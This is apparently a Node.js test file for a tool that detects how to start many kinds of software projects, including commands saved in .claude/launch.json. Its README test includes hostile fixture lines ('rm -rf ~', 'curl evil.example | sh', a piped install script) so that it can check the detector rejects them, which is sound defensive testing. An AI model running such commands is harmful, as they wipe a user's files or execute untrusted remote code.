'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { detectProject, fillMissingCommand } = require('../src/main/detect');
const { scanFolder } = require('../src/main/scan');
const platform = require('../src/main/platform');

// These are the recipes as they come out on a Mac, whichever system the tests run on.
// The Windows and Linux forms are checked in platform.test.js.
platform.force('darwin');

/** Creates a folder from { 'relative/path': 'content' } and returns its path. */
function fixture(name, files) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'rma-detect-'));
  const dir = path.join(root, name);
  fs.mkdirSync(dir);
  for (const [rel, content] of Object.entries(files)) {
    const file = path.join(dir, rel);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, typeof content === 'string' ? content : JSON.stringify(content));
  }
  return dir;
}

test('Next.js: dev script, default port, install only when node_modules is missing', () => {
  const dir = fixture('shop', {
    'package.json': { scripts: { dev: 'next dev', build: 'next build', start: 'next start' }, dependencies: { next: '15', react: '19' } },
  });
  const r = detectProject(dir);
  assert.equal(r.name, 'shop');
  assert.equal(r.framework, 'Next.js');
  assert.equal(r.uncertain, false);
  assert.equal(r.services.length, 1);
  assert.deepEqual(
    { command: r.services[0].command, setup: r.services[0].setup, setupCheck: r.services[0].setupCheck, port: r.services[0].port },
    { command: 'npm run dev', setup: 'npm install', setupCheck: 'node_modules', port: 3000 },
  );
});

test('the lock file decides the package manager, and a port in the script wins', () => {
  const dir = fixture('dash', {
    'package.json': { scripts: { dev: 'vite --port 4010' }, devDependencies: { vite: '6' } },
    'pnpm-lock.yaml': '',
  });
  const s = detectProject(dir).services[0];
  assert.equal(s.command, 'pnpm dev');
  assert.equal(s.setup, 'pnpm install');
  assert.equal(s.port, 4010);
});

test('a package with no dev or start script is flagged, not guessed', () => {
  const dir = fixture('lib', { 'package.json': { scripts: { test: 'node test.js' } } });
  const r = detectProject(dir);
  assert.equal(r.services[0].command, '');
  assert.equal(r.uncertain, true);
  assert.match(r.reason, /no dev or start script/);
});

test('Flask: runs the entry file through a virtual environment and reads its port', () => {
  const dir = fixture('api', {
    'requirements.txt': 'flask\n',
    'app.py': 'from flask import Flask\napp = Flask(__name__)\nif __name__ == "__main__":\n    app.run(port=8765)\n',
    'backup_app.py': 'from flask import Flask\napp = Flask(__name__)\nif __name__ == "__main__":\n    app.run()\n',
  });
  const r = detectProject(dir);
  const s = r.services[0];
  assert.equal(r.framework, 'Flask');
  assert.equal(s.command, '.venv/bin/python app.py');
  assert.equal(s.setup, 'python3 -m venv .venv && .venv/bin/python -m pip install -r requirements.txt');
  assert.equal(s.setupCheck, '.venv');
  assert.equal(s.port, 8765);
});

test('an existing virtual environment is reused whatever it is called', () => {
  const dir = fixture('tool', {
    'requirements.txt': 'rich\n',
    'main.py': 'if __name__ == "__main__":\n    print("hi")\n',
    'myenv/pyvenv.cfg': 'home = /usr/bin\n',
    'myenv/bin/python': '',
  });
  const s = detectProject(dir).services[0];
  assert.equal(s.command, 'myenv/bin/python main.py');
  assert.equal(s.setupCheck, 'myenv');
});

test('FastAPI without its own runner is started with uvicorn', () => {
  const dir = fixture('svc', {
    'requirements.txt': 'fastapi\nuvicorn\n',
    'server.py': 'from fastapi import FastAPI\napi = FastAPI()\n',
  });
  const r = detectProject(dir);
  assert.equal(r.framework, 'FastAPI');
  assert.equal(r.services[0].command, '.venv/bin/python -m uvicorn server:api --reload');
  assert.equal(r.services[0].port, 8000);
});

test('Python with no obvious entry file gets no command', () => {
  const dir = fixture('scripts', { 'requirements.txt': 'requests\n', 'lib/util.py': 'x = 1\n' });
  const r = detectProject(dir);
  assert.equal(r.services[0].command, '');
  assert.equal(r.uncertain, true);
});

test('Swift package with several executables picks the one named after the package', () => {
  const dir = fixture('Ledgerly', {
    'Package.swift': 'let package = Package(\n  name: "Ledgerly",\n  products: [\n    .executable(name: "Ledgerly", targets: ["Ledgerly"]),\n    .executable(name: "ledgerly-lookup", targets: ["Lookup"]),\n  ])\n',
  });
  const r = detectProject(dir);
  assert.equal(r.services[0].command, 'swift run Ledgerly');
  assert.equal(r.uncertain, false);
});

test('frontend + backend folders become one project with two parts', () => {
  const dir = fixture('chat', {
    'frontend/package.json': { scripts: { dev: 'vite' }, devDependencies: { vite: '6' } },
    'backend/requirements.txt': 'flask\n',
    'backend/app.py': 'from flask import Flask\napp = Flask(__name__)\napp.run()\n',
  });
  const r = detectProject(dir);
  assert.equal(r.type, 'multi');
  assert.deepEqual(r.services.map((s) => [s.name, s.cwd, s.command]), [
    ['Backend', 'backend', '.venv/bin/python app.py'],
    ['Frontend', 'frontend', 'npm run dev'],
  ]);
});

const BARE_SERVER = `import { createServer } from 'node:http';
const PORT = Number(process.env.PORT) || 4321;
createServer((req, res) => res.end('ok')).listen(PORT, '127.0.0.1');
`;

test('a Node server with no package.json, kept in a sub-folder next to a website, is found', async () => {
  const dir = fixture('company', {
    'README.md': '# Company',
    'admin/server.mjs': BARE_SERVER,
    'admin/start-admin.command': '#!/bin/zsh\ncd "${0:A:h}"\nnode server.mjs\n',
    'admin/public/index.html': '<h1>dashboard</h1>',
    'site/index.html': '<h1>public website</h1>',
  });
  const recipe = detectProject(dir);
  assert.equal(recipe.name, 'company');
  assert.equal(recipe.uncertain, false);
  assert.equal(recipe.services.length, 1, 'the website folder is not a second part');
  const [part] = recipe.services;
  assert.deepEqual([part.name, part.command, part.cwd, part.port, part.setup], ['Admin', 'node server.mjs', 'admin', 4321, '']);
  assert.match(recipe.reason, /admin folder/);

  const found = await scanFolder(path.dirname(dir));
  assert.deepEqual(found.map((r) => r.name), ['company'], 'a folder scan lists it too');
});

test('a script for a web page is not mistaken for a Node program', () => {
  const dir = fixture('page', {
    'index.html': '<script src="app.js"></script>',
    'app.js': 'document.querySelector("h1").textContent = "hi"; bus.listen("x");',
  });
  const recipe = detectProject(dir);
  assert.equal(recipe.framework, 'Static site');
  assert.equal(recipe.services[0].command, 'python3 -m http.server 8000');
});

test('a start script with its own name is found and run with the shell it asks for', () => {
  const zsh = detectProject(fixture('tool', {
    'start-admin.command': '#!/bin/zsh\necho hi\n',
    'run-tests.sh': '#!/bin/bash\necho tests\n',
    'install.command': '#!/bin/zsh\necho install\n',
  }));
  assert.equal(zsh.services[0].command, 'zsh start-admin.command');
  assert.equal(zsh.uncertain, false);

  const bash = detectProject(fixture('tool2', { 'start.sh': '#!/usr/bin/env bash\necho hi\n', 'serve_docs.sh': 'echo docs\n' }));
  assert.equal(bash.services[0].command, 'bash start.sh', 'the plain name wins');

  const unsure = detectProject(fixture('tool3', { 'dev-api.sh': 'echo a\n', 'dev-web.sh': 'echo b\n' }));
  assert.equal(unsure.services[0].command, 'bash dev-api.sh');
  assert.equal(unsure.uncertain, true, 'two candidates: a guess');
});

test('a saved project with no command is filled in once it can be recognised, and nothing else is touched', () => {
  const dir = fixture('later', { 'server.js': "const http = require('http');\nhttp.createServer(() => {}).listen(4000);\n" });
  const saved = { id: 'abc', name: 'My name for it', path: dir, notes: 'keep me', pinned: true, uncertain: true,
    services: [{ id: 's1', name: 'App', command: '', cwd: '', setup: '', setupCheck: '', port: null, env: {} }] };
  const filled = fillMissingCommand(saved);
  assert.deepEqual([filled.id, filled.name, filled.notes, filled.pinned], ['abc', 'My name for it', 'keep me', true]);
  assert.deepEqual([filled.services[0].command, filled.services[0].port, filled.uncertain], ['node server.js', 4000, false]);

  const mine = { ...saved, services: [{ ...saved.services[0], command: 'my own command' }] };
  assert.equal(fillMissingCommand(mine), null, 'a project that has a command is left alone');
  assert.equal(fillMissingCommand({ ...saved, path: path.join(dir, 'gone') }), null, 'a missing folder is left alone');
  assert.equal(fillMissingCommand({ ...saved, path: fixture('empty', { 'notes.txt': 'x' }) }), null, 'still unknown: left alone');
});

test('run commands saved in .claude/launch.json are used, and leftovers from one-off checks are not', async () => {
  const dir = fixture('studio two', {
    'site/package.json': { scripts: { dev: 'vite --host 127.0.0.1' }, devDependencies: { vite: '^6' } },
    'engine/server.py': 'print("hi")',
    'start-website.ps1': 'python -m engine.server',
  });
  const tmp = '/private/tmp/claude-501/x/scratchpad/check-data';
  fs.mkdirSync(path.join(dir, '.claude'));
  fs.writeFileSync(path.join(dir, '.claude', 'launch.json'), JSON.stringify({ version: '0.0.1', configurations: [
    { name: 'site-dev', runtimeExecutable: 'npm', runtimeArgs: ['--prefix', path.join(dir, 'site'), 'run', 'dev', '--', '--port', '5179', '--strictPort'], port: 5179 },
    { name: 'vector-studio', runtimeExecutable: '/usr/bin/env', runtimeArgs: [`DYLD_LIBRARY_PATH=${dir}/build/mac`, 'python3', '-m', 'engine.server', '--port', '4173'], port: 4173 },
    { name: 'vectorizip-check', runtimeExecutable: '/usr/bin/env', runtimeArgs: [`VECTORIZIP_DATA=${tmp}`, 'python3', '-m', 'engine.server', '--port', '4181'], port: 4181 },
    { name: 'site-dev-check', runtimeExecutable: '/usr/bin/env', runtimeArgs: ['ENGINE=http://127.0.0.1:4181', 'npm', 'run', 'dev'], port: 5180 },
    { name: 'aitest-local', runtimeExecutable: 'python3', runtimeArgs: ['-m', 'http.server', '5190', '--directory', `${tmp}/ai`], port: 5190 },
    { name: 'already-running', url: 'http://127.0.0.1:8766', port: 8766 },
  ] }));

  const recipe = detectProject(dir);
  assert.equal(recipe.uncertain, false);
  assert.equal(recipe.type, 'multi');
  assert.equal(recipe.framework, 'Vite + Python');
  assert.match(recipe.reason, /launch\.json/);
  assert.deepEqual(recipe.services.map((s) => [s.name, s.cwd, s.command, s.port, s.setup, s.setupCheck]), [
    ['Site dev', 'site', 'npm run dev -- --port 5179 --strictPort', 5179, 'npm install', 'node_modules'],
    // The folder name has a space, so the value is quoted; it is set on the command line because
    // macOS drops DYLD_ settings that are passed in through the shell's own environment.
    ['Vector studio', '', `DYLD_LIBRARY_PATH='${dir}/build/mac' python3 -m engine.server --port 4173`, 4173, '', ''],
  ]);

  const found = await scanFolder(path.dirname(dir));
  assert.deepEqual(found.map((r) => r.name), ['studio two'], 'a folder scan lists it');
});

test('launch.json: shell one-liners, a virtual environment and a plain npm script', () => {
  const launch = (dir, configurations) => {
    fs.mkdirSync(path.join(dir, '.claude'), { recursive: true });
    fs.writeFileSync(path.join(dir, '.claude', 'launch.json'), JSON.stringify({ configurations }));
    return detectProject(dir);
  };

  const shell = launch(fixture('one', { 'package.json': { scripts: { dev: 'vite' }, devDependencies: { vite: '^6' } } }), [
    { name: 'dev', runtimeExecutable: '/bin/sh', runtimeArgs: ['-c', 'API=http://127.0.0.1:4183 exec npm run dev -- --port 5173 --strictPort'], port: 5173 },
  ]);
  assert.deepEqual([shell.services[0].command, shell.services[0].port, shell.services[0].setup, shell.framework],
    ['API=http://127.0.0.1:4183 exec npm run dev -- --port 5173 --strictPort', 5173, 'npm install', 'Vite']);

  // The saved command wins over the guess (which would be uvicorn on port 8000 without -X utf8).
  const python = launch(fixture('two', { 'requirements.txt': 'fastapi\nuvicorn', 'server.py': 'from fastapi import FastAPI\napp = FastAPI()\n' }), [
    { name: 'studio', runtimeExecutable: '.venv/bin/python', runtimeArgs: ['-X', 'utf8', '-m', 'uvicorn', 'server:app', '--host', '127.0.0.1', '--port', '8091'], port: 8091 },
  ]);
  const [part] = python.services;
  assert.deepEqual([part.command, part.port, part.setupCheck, python.framework],
    ['.venv/bin/python -X utf8 -m uvicorn server:app --host 127.0.0.1 --port 8091', 8091, '.venv', 'FastAPI']);
  assert.equal(part.setup, 'python3 -m venv .venv && .venv/bin/python -m pip install -r requirements.txt');

  // The same server saved three times on different ports is one part, next to the frontend.
  const variants = launch(fixture('five', { 'package.json': { scripts: { dev: 'vite' }, devDependencies: { vite: '^6' } }, 'public/index.php': '<?php' }), [
    { name: 'api', runtimeExecutable: '/bin/sh', runtimeArgs: ['-c', 'cd public && DOMAINS=app.test,127.0.0.1:8000 php -S 127.0.0.1:8000 ../server.php'], port: 8000 },
    { name: 'vite', runtimeExecutable: 'npm', runtimeArgs: ['run', 'dev'], port: 5173 },
    { name: 'api-8001', runtimeExecutable: '/bin/sh', runtimeArgs: ['-c', 'cd public && DOMAINS=app.test,127.0.0.1:8000,localhost:8001 php -S localhost:8001 ../server.php'], port: 8001 },
    { name: 'api-8002', runtimeExecutable: '/bin/sh', runtimeArgs: ['-c', 'cd public && DOMAINS=app.test,127.0.0.1:8002 php -S 127.0.0.1:8002 ../server.php'], port: 8002 },
    { name: 'developer-docs', runtimeExecutable: 'python3', runtimeArgs: ['-m', 'http.server', '8790', '--directory', 'docs/public'], port: 8790 },
    { name: 'api-big-uploads', runtimeExecutable: '/bin/sh', runtimeArgs: ['-c', 'cd public && php -d upload_max_filesize=64M -S 127.0.0.1:8000 ../server.php'], port: 8000 },
  ]);
  assert.deepEqual(variants.services.map((s) => [s.name, s.port]), [['Api', 8000], ['Vite', 5173]]);

  // Nothing usable in the file: detection carries on as if it was not there.
  const empty = launch(fixture('three', { 'package.json': { scripts: { dev: 'next dev' }, dependencies: { next: '15' } } }), [
    { name: 'preview', url: 'http://127.0.0.1:3000', port: 3000 },
  ]);
  assert.deepEqual([empty.services[0].command, empty.framework], ['npm run dev', 'Next.js']);
  const broken = fixture('four', { 'package.json': { scripts: { dev: 'next dev' }, dependencies: { next: '15' } }, '.claude/launch.json': '{ not json' });
  assert.equal(detectProject(broken).services[0].command, 'npm run dev');
});

test('a folder with nothing recognisable still returns an editable recipe', () => {
  const dir = fixture('misc', { 'notes.txt': 'hello' });
  const r = detectProject(dir);
  assert.equal(r.services.length, 1);
  assert.equal(r.services[0].command, '');
  assert.equal(r.uncertain, true);
});

test('scan lists each project once, names generic folders after their parent, and skips excluded folders', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'rma-scan-'));
  const put = (rel, content) => {
    const file = path.join(root, rel);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, content);
  };
  const pkg = JSON.stringify({ scripts: { dev: 'vite' }, devDependencies: { vite: '6' } });
  put('alpha/package.json', pkg);
  put('alpha/node_modules/dep/package.json', pkg);     // dependency, not a project
  put('alpha/packages/inner/package.json', pkg);       // nested inside a project
  put('group/photo-lab/app/Cargo.toml', '[package]\nname = "x"\n');
  put('group/beta/requirements.txt', 'flask\n');
  put('group/beta/app.py', 'from flask import Flask\napp = Flask(__name__)\napp.run()\n');
  put('skipme/package.json', pkg);
  put('photos/holiday/img.txt', 'x');
  put('.hidden/package.json', pkg);

  const found = await scanFolder(root, { exclude: [path.join(root, 'skipme')] });
  assert.deepEqual(found.map((r) => r.name), ['alpha', 'beta', 'photo-lab']);
  assert.equal(found[2].services[0].command, 'cargo run');
});

// ---------------------------------------------------------------- more kinds of projects

/** One part's command, setup, port and how sure the detector is, for short comparisons. */
function summary(dir) {
  const r = detectProject(dir);
  const s = r.services[0];
  return { framework: r.framework, command: s.command, setup: s.setup, port: s.port, uncertain: r.uncertain, parts: r.services.length };
}

test('many kinds of projects are recognised from the file that names them', () => {
  const cases = [
    ['Spring Boot with the Maven wrapper', { 'pom.xml': '<artifactId>spring-boot-starter-web</artifactId>', mvnw: '' },
      { framework: 'Spring Boot', command: './mvnw spring-boot:run', port: 8080, uncertain: false }],
    ['plain Maven without a start class is a guess', { 'pom.xml': '<project></project>' },
      { framework: 'Java (Maven)', command: 'mvn compile exec:java', port: null, uncertain: true }],
    ['Spring Boot with Gradle', { 'build.gradle.kts': 'plugins { id("org.springframework.boot") version "3.4.0" }', gradlew: '' },
      { framework: 'Spring Boot', command: './gradlew bootRun', port: 8080, uncertain: false }],
    ['Gradle application', { 'build.gradle': "plugins { id 'application' }\napplication { mainClass = 'demo.Main' }" },
      { framework: 'Java (Gradle)', command: 'gradle run', port: null, uncertain: false }],
    ['Android opens in Android Studio', { 'settings.gradle': 'include ":app"', 'app/build.gradle': "plugins { id 'com.android.application' }" },
      { framework: 'Android', command: 'open -a "Android Studio" .', port: null, uncertain: false }],
    ['ASP.NET Core with its saved port', {
      'Shop.csproj': '<Project Sdk="Microsoft.NET.Sdk.Web"></Project>',
      'Properties/launchSettings.json': { profiles: { http: { applicationUrl: 'https://localhost:7120;http://localhost:5120' } } },
    }, { framework: 'ASP.NET Core', command: 'dotnet run', port: 5120, uncertain: false }],
    ['a .NET solution: the project that starts, not its tests', {
      'Shop.sln': '',
      'Shop.Api/Shop.Api.csproj': '<Project Sdk="Microsoft.NET.Sdk.Web"></Project>',
      'Shop.Core/Shop.Core.csproj': '<Project Sdk="Microsoft.NET.Sdk"></Project>',
      'Shop.Tests/Shop.Tests.csproj': '<Project Sdk="Microsoft.NET.Sdk"><OutputType>Exe</OutputType></Project>',
    }, { framework: 'ASP.NET Core', command: 'dotnet run --project Shop.Api/Shop.Api.csproj', port: null, uncertain: false }],
    ['Deno task', { 'deno.json': { tasks: { dev: 'deno run -A --watch main.ts' } }, 'main.ts': '' },
      { framework: 'Deno', command: 'deno task dev', port: null, uncertain: false }],
    ['Phoenix', { 'mix.exs': 'defp deps do [{:phoenix, "~> 1.7"}] end' },
      { framework: 'Phoenix', command: 'mix phx.server', setup: 'mix deps.get', port: 4000, uncertain: false }],
    ['Hugo', { 'hugo.toml': 'title = "Blog"', 'content/post.md': '' },
      { framework: 'Hugo', command: 'hugo server', port: 1313, uncertain: false }],
    ['MkDocs', { 'mkdocs.yml': 'site_name: Docs' },
      { framework: 'MkDocs', command: 'mkdocs serve', port: 8000, uncertain: false }],
    ['justfile', { justfile: 'build:\n  cargo build\n\ndev port="3000":\n  cargo watch -x run\n' },
      { framework: 'just', command: 'just dev', port: null, uncertain: false }],
    ['Taskfile', { 'Taskfile.yml': 'version: "3"\ntasks:\n  build:\n    cmds: [go build]\n  start:\n    cmds: [go run .]\n' },
      { framework: 'Task', command: 'task start', port: null, uncertain: false }],
    ['Zig', { 'build.zig': '' }, { framework: 'Zig', command: 'zig build run', port: null, uncertain: false }],
    ['Rack app', { Gemfile: 'gem "sinatra"', 'config.ru': 'run App' },
      { framework: 'Ruby (Rack)', command: 'bundle exec rackup', setup: 'bundle install', port: 9292, uncertain: false }],
    ['Laravel with its own dev script', { artisan: '', 'composer.json': { scripts: { dev: ['npx concurrently ...'] } } },
      { framework: 'Laravel', command: 'composer run dev', setup: 'composer install', port: 8000, uncertain: false }],
    ['plain Dart program', { 'pubspec.yaml': 'name: tool\nenvironment:\n  sdk: ^3.0.0\n', 'bin/tool.dart': '' },
      { framework: 'Dart', command: 'dart run', setup: 'dart pub get', port: null, uncertain: false }],
    ['Python with uv', { 'pyproject.toml': '[project]\nname = "api"\n', 'uv.lock': '', 'main.py': 'from fastapi import FastAPI\napp = FastAPI()\n' },
      { framework: 'FastAPI', command: '.venv/bin/python -m uvicorn main:app --reload', setup: 'uv sync', port: 8000, uncertain: false }],
    ['Python with Poetry', { 'pyproject.toml': '[tool.poetry]\nname = "bot"\n', 'bot.py': 'if __name__ == "__main__":\n    print("hi")\n' },
      { framework: 'Python', command: 'poetry run python bot.py', setup: 'poetry install', port: null, uncertain: false }],
    ['Docusaurus', { 'package.json': { scripts: { start: 'docusaurus start' }, dependencies: { '@docusaurus/core': '3' } } },
      { framework: 'Docusaurus', command: 'npm start', setup: 'npm install', port: 3000, uncertain: false }],
    ['a Rust library has nothing to start', { 'Cargo.toml': '[package]\nname = "lib"\n', 'src/lib.rs': '' },
      { framework: 'Rust', command: 'cargo run', port: null, uncertain: true }],
    ['a Rust program', { 'Cargo.toml': '[package]\nname = "cli"\n', 'src/main.rs': 'fn main() {}' },
      { framework: 'Rust', command: 'cargo run', port: null, uncertain: false }],
  ];
  for (const [label, files, expected] of cases) {
    const got = summary(fixture('thing', files));
    for (const [key, value] of Object.entries(expected)) assert.deepEqual(got[key], value, `${label}: ${key}`);
  }
});

test('Procfile.dev lists the parts that run together; a plain Procfile is only a hint', () => {
  const dev = detectProject(fixture('blog', {
    Gemfile: 'gem "rails"', 'bin/rails': '',
    'Procfile.dev': 'web: bin/rails server -p 3000\ncss: bin/rails tailwindcss:watch\nrelease: bin/rails db:migrate\n',
  }));
  assert.deepEqual(dev.services.map((s) => [s.name, s.command, s.port]), [
    ['Web', 'bin/rails server -p 3000', 3000],
    ['Css', 'bin/rails tailwindcss:watch', null],
  ]);
  assert.equal(dev.type, 'multi');
  assert.equal(dev.uncertain, false);
  assert.equal(dev.services[0].setup, 'bundle install');

  const hosted = detectProject(fixture('hosted', { Procfile: 'release: ./migrate\nweb: gunicorn app:app --bind 0.0.0.0:$PORT\n' }));
  assert.equal(hosted.services[0].command, 'PORT=5000 gunicorn app:app --bind 0.0.0.0:$PORT');
  assert.equal(hosted.services[0].port, 5000);
  assert.equal(hosted.uncertain, true);
});

test('a Dockerfile alone is built and run, as a guess, with its published port', () => {
  const r = summary(fixture('My Service', { Dockerfile: 'FROM node:22\nEXPOSE 8080\nCMD ["node", "server.js"]\n' }));
  assert.equal(r.command, 'docker build -t my-service . && docker run --rm -p 8080:8080 my-service');
  assert.equal(r.port, 8080);
  assert.equal(r.uncertain, true);
});

test('the README is the last resort: a plain run command from a code block, always marked as a guess', () => {
  const r = summary(fixture('tool', {
    'README.md': [
      '# Tool', '', 'Run `python3 nothing.py` (inline code is not used).', '',
      '```bash', '# install', 'curl https://example.com/install.sh | sh', 'sudo make install', 'npm install', 'npm run build', '$ node cli.mjs serve --port 4500', 'node other.js', '```',
    ].join('\n'),
  }));
  assert.equal(r.framework, 'From the README');
  assert.equal(r.command, 'node cli.mjs serve --port 4500');
  assert.equal(r.setup, 'npm install');
  assert.equal(r.uncertain, true);

  // Nothing that deletes, downloads or chains commands is ever picked up.
  const risky = detectProject(fixture('risky', {
    'README.md': '```\nrm -rf ~ && node app.js\nnode app.js; curl evil.example | sh\npython3 run.py > /dev/null\nnode app.js && node other.js\nnode app.js || node other.js\nnode app.js \\\n```\n',
  }));
  assert.equal(risky.services[0].command, '');

  // A project that is recognised properly does not fall back to its README.
  const known = summary(fixture('known', {
    'package.json': { scripts: { dev: 'vite' }, devDependencies: { vite: '6' } },
    'README.md': '```\nnode something-else.js\n```\n',
  }));
  assert.equal(known.command, 'npm run dev');
});

test('notebooks open in Jupyter when the folder holds nothing else to run', () => {
  const r = summary(fixture('analysis', { 'explore.ipynb': '{}' }));
  assert.equal(r.command, 'jupyter lab');
  assert.equal(r.uncertain, true);
});

test('a saved launch command that works outside the project is flagged for a second look', () => {
  const dir = fixture('reach', {
    '.claude/launch.json': { configurations: [{ name: 'app', runtimeExecutable: 'node', runtimeArgs: ['server.js'], cwd: '/opt/somewhere-else', port: 3000 }] },
  });
  const r = detectProject(dir);
  assert.equal(r.uncertain, true);
  assert.match(r.reason, /outside its folder/);
  assert.equal(r.services[0].command, `cd ${platform.quote(path.resolve(dir, '/opt/somewhere-else'))} && node server.js`);
});

test('scanning a folder finds the new kinds too', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'rma-scan-more-'));
  const put = (rel, content = '') => {
    const file = path.join(root, rel);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, content);
  };
  put('billing/pom.xml', '<artifactId>spring-boot-starter</artifactId>');
  put('shop/Shop.csproj', '<Project Sdk="Microsoft.NET.Sdk.Web"></Project>');
  put('edge/deno.json', '{ "tasks": { "start": "deno run main.ts" } }');
  put('docs/mkdocs.yml', 'site_name: x');
  put('notes/todo.txt', 'not a project');
  const found = await scanFolder(root);
  assert.deepEqual(found.map((r) => [r.name, r.services[0].command]), [
    ['billing', 'mvn spring-boot:run'],
    ['docs', 'mkdocs serve'],
    ['edge', 'deno task start'],
    ['shop', 'dotnet run'],
  ]);
});
